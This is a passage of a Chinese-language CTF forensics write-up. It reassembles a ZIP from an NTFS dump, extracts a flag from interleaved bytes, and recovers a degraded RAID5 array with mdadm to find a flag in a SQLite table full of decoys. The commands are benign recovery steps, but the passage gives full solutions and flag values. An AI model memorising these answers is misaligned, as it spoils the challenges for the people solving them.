part2 = data[0x5af00:0x5b781]
```

两段长度刚好相同：

```text
part1 = 0x881 bytes
part2 = 0x881 bytes
```

合并后：

```python
zip_data = part1 + part2
Path("recovered.zip").write_bytes(zip_data)
```

检查 ZIP：

```python
import zipfile

with zipfile.ZipFile("recovered.zip") as z:
    z.printdir()
    text = z.read("text.txt")
    Path("text.txt").write_bytes(text)
```

输出：

```text
File Name    Modified             Size
text.txt                          4240
```

CRC 校验正常，说明 ZIP 还原成功。

---

### 分析 text.txt

提取出来的 `text.txt` 大小为：

```text
4240 bytes
```

这个大小有明显特征：

```text
4240 = 16 * 265
```

直接查看内容，发现整体像高熵随机数据，没有明显字符串。

因此考虑它可能是按固定宽度交织隐藏数据。

对 `text.txt` 按 16 字节为一组，分别提取每组的第 `0~15` 个字节：

```python
from pathlib import Path
import re

text = Path("text.txt").read_bytes()

for offset in range(16):
    stream = text[offset::16]
    m = re.search(rb"FLAG\{[^}]+\}", stream)
    if m:
        print("offset =", offset)
        print(m.group().decode())
```

运行结果：

```text
offset = 0
FLAG{DE6DDD7A-5D57-415A-99D7-6C0CE3F688BC}
```

说明真实 flag 被藏在每 16 字节的第 0 个字节流中。

---

### 完整解题脚本

```python
from pathlib import Path
import zipfile
import io
import re

# 读取原始 dump
data = Path("ntfs_dump.bin").read_bytes()

# 第一段：本地文件头和前半部分数据
# 前两个字节 PK 被噪声模板借用，因此手动补上
part1 = b"PK" + data[0x591092:0x591911]

# 第二段：后半部分数据 + ZIP 中央目录 + EOCD
part2 = data[0x5af00:0x5b781]

# 重组 ZIP
zip_data = part1 + part2
Path("recovered.zip").write_bytes(zip_data)

# 读取 ZIP 中的 text.txt
with zipfile.ZipFile(io.BytesIO(zip_data)) as z:
    info = z.getinfo("text.txt")
    print("[+] recovered:", info.filename)
    print("[+] size:", info.file_size)
    print("[+] crc:", hex(info.CRC))

    text = z.read("text.txt")
    Path("recovered_text.bin").write_bytes(text)

# 按 16 字节交织提取
for offset in range(16):
    stream = text[offset::16]
    m = re.search(rb"FLAG\{[^}]+\}", stream)
    if m:
        print("[+] offset:", offset)
        print("[+] flag:", m.group().decode())
        Path("flag_stream_offset0.bin").write_bytes(stream)
        break
```
## database

### 题目信息

题目给出一个业务服务器备份压缩包，提示为 RAID 5 服务器只保留了部分数据，需要检查残留证据，尽可能还原有用内容并找出隐藏的 flag。
### 解压与初步分析

拿到附件后先查看压缩包内容：

```bash
unzip -l database_42434e987cc590f5962cfc2a474c93eb.zip
```

发现其中包含两个 gzip 压缩的磁盘镜像：

```text
disk1.img.gz
disk2.img.gz
```

解压：

```bash
gunzip -k disk1.img.gz
gunzip -k disk2.img.gz
```

查看文件类型：

```bash
file disk1.img disk2.img
```

结果显示两个镜像都是 Linux Software RAID 成员盘：

```text
disk1.img: Linux Software RAID version 1.2 ... level=5 disks=3
disk2.img: Linux Software RAID version 1.2 ... level=5 disks=3
```

说明这不是普通单盘文件系统，而是 Linux MD RAID 阵列的一部分。

---

### 分析 RAID 元数据

继续查看 RAID 信息：

```bash
mdadm --examine disk1.img disk2.img
```

可以得到关键参数：

```text
RAID Level : raid5
Raid Devices : 3
Chunk Size : 512K
Layout : left-symmetric
Metadata : 1.2
Data Offset : 2 MiB
```

同时可以判断当前只保留了 2 块成员盘，原阵列一共有 3 块盘。

也就是说，这是一个缺失 1 块盘的 RAID5 阵列。

RAID5 本身可以容忍一块盘损坏，因此只要参数正确，仍然可以用降级模式恢复出逻辑卷。

---

### 降级重组 RAID5

先将两个镜像挂载成 loop 设备：

```bash
sudo losetup -fP disk1.img
sudo losetup -fP disk2.img
losetup -a
```

假设得到的设备为：

```text
/dev/loop0
/dev/loop1
```

使用 `mdadm` 以降级方式重组 RAID5：

```bash
sudo mdadm --assemble --run /dev/md0 /dev/loop0 /dev/loop1 missing
```

如果自动组装失败，可以加 `--force`：

```bash
sudo mdadm --assemble --run --force /dev/md0 /dev/loop0 /dev/loop1 missing
```

重组成功后查看文件系统：

```bash
sudo file -s /dev/md0
```

可以识别出 ext4 文件系统。

为了避免破坏证据，只读挂载：

```bash
sudo mkdir /mnt/raid5
sudo mount -o ro /dev/md0 /mnt/raid5
```

成功挂载后，可以看到完整的 Linux 目录结构：

```text
/etc
/home
/usr
/var
/opt
...
```

说明 RAID5 恢复成功。

---

### 搜索可疑文件

进入恢复出的文件系统后，先列出普通文件：

```bash
find /mnt/raid5 -type f
```

发现几个比较关键的路径：

```text
/etc/companydb/config.ini
/usr/local/bin/backup.sh
/var/log/companydb.log
/var/lib/companydb/important.db
/var/lib/companydb/backups/20251009_important.db
/var/backup/important.db
```

其中 `/etc/companydb/config.ini` 中写明了业务数据库路径：

```ini
[database]
path = /var/lib/companydb/important.db
```

这说明 `/var/lib/companydb/important.db` 是重点文件。

日志中也可以看到 RAID 故障记录：

```bash
grep -iE "raid|disk|backup" /mnt/raid5/var/log/companydb.log
```

关键内容：

```text
2025-10-01 14:32:11 RAID array degradation detected - operating in reduced redundancy mode
2025-10-01 14:35:00 Disk /dev/sdc failed completely. System continuing with remaining disks.
```

这与题目描述的“RAID5 业务服务器备份只保留下部分资料”相对应。

---

### 分析 SQLite 数据库

查看数据库文件类型：

```bash
file /mnt/raid5/var/lib/companydb/important.db
```

结果为 SQLite 数据库。

使用 sqlite3 查看表：

```bash
sqlite3 /mnt/raid5/var/lib/companydb/important.db ".tables"
```

发现表结构中有一个非常可疑的表：

```text
flag_not_here
```

虽然表名看起来像是在误导，但仍然需要检查：

```bash
sqlite3 /mnt/raid5/var/lib/companydb/important.db \
"select * from flag_not_here;"
```

查询结果：

```text
1|Decoy|This is a fake flag to distract you|flag{not_the_one_you_need}|1|2025-09-25
2|Distraction|Another misleading entry|flag{not_really_this_one}|1|2025-09-26
3|Red Herring|Just more data to confuse|flag{looks_like_a_flag_but_no}|1|2025-09-27
4|System|Critical system flag|flag{raid5_recovery_1s_1mportant}|1|2025-09-30
```

表里一共有 4 条类似 flag 的记录，前三条的分类和描述明显是干扰项：

```text
Decoy
Distraction
Red Herring
```

最后一条记录的分类是：

```text
System
```

描述为：

```text
Critical system flag
```

因此可以判断真实 flag 是第 4 条。

---

### 校验备份数据库

恢复出的文件系统中还有两个数据库备份：

```text
/var/lib/companydb/backups/20251009_important.db
/var/backup/important.db
```

计算 hash：

```bash
sha256sum \
/mnt/raid5/var/lib/companydb/important.db \
/mnt/raid5/var/lib/companydb/backups/20251009_important.db \
/mnt/raid5/var/backup/important.db
```

结果一致：

```text
343287717a313565055710dcbea0e5ae19165ab5deaa027f07c55e3bcc876f23  important.db
343287717a313565055710dcbea0e5ae19165ab5deaa027f07c55e3bcc876f23  20251009_important.db
343287717a313565055710dcbea0e5ae19165ab5deaa027f07c55e3bcc876f23  important.db
```

说明主数据库和备份数据库内容一致，flag 结果可信。

---

### flag

最终 flag 为：

```text
flag{raid5_recovery_1s_1mportant}
```
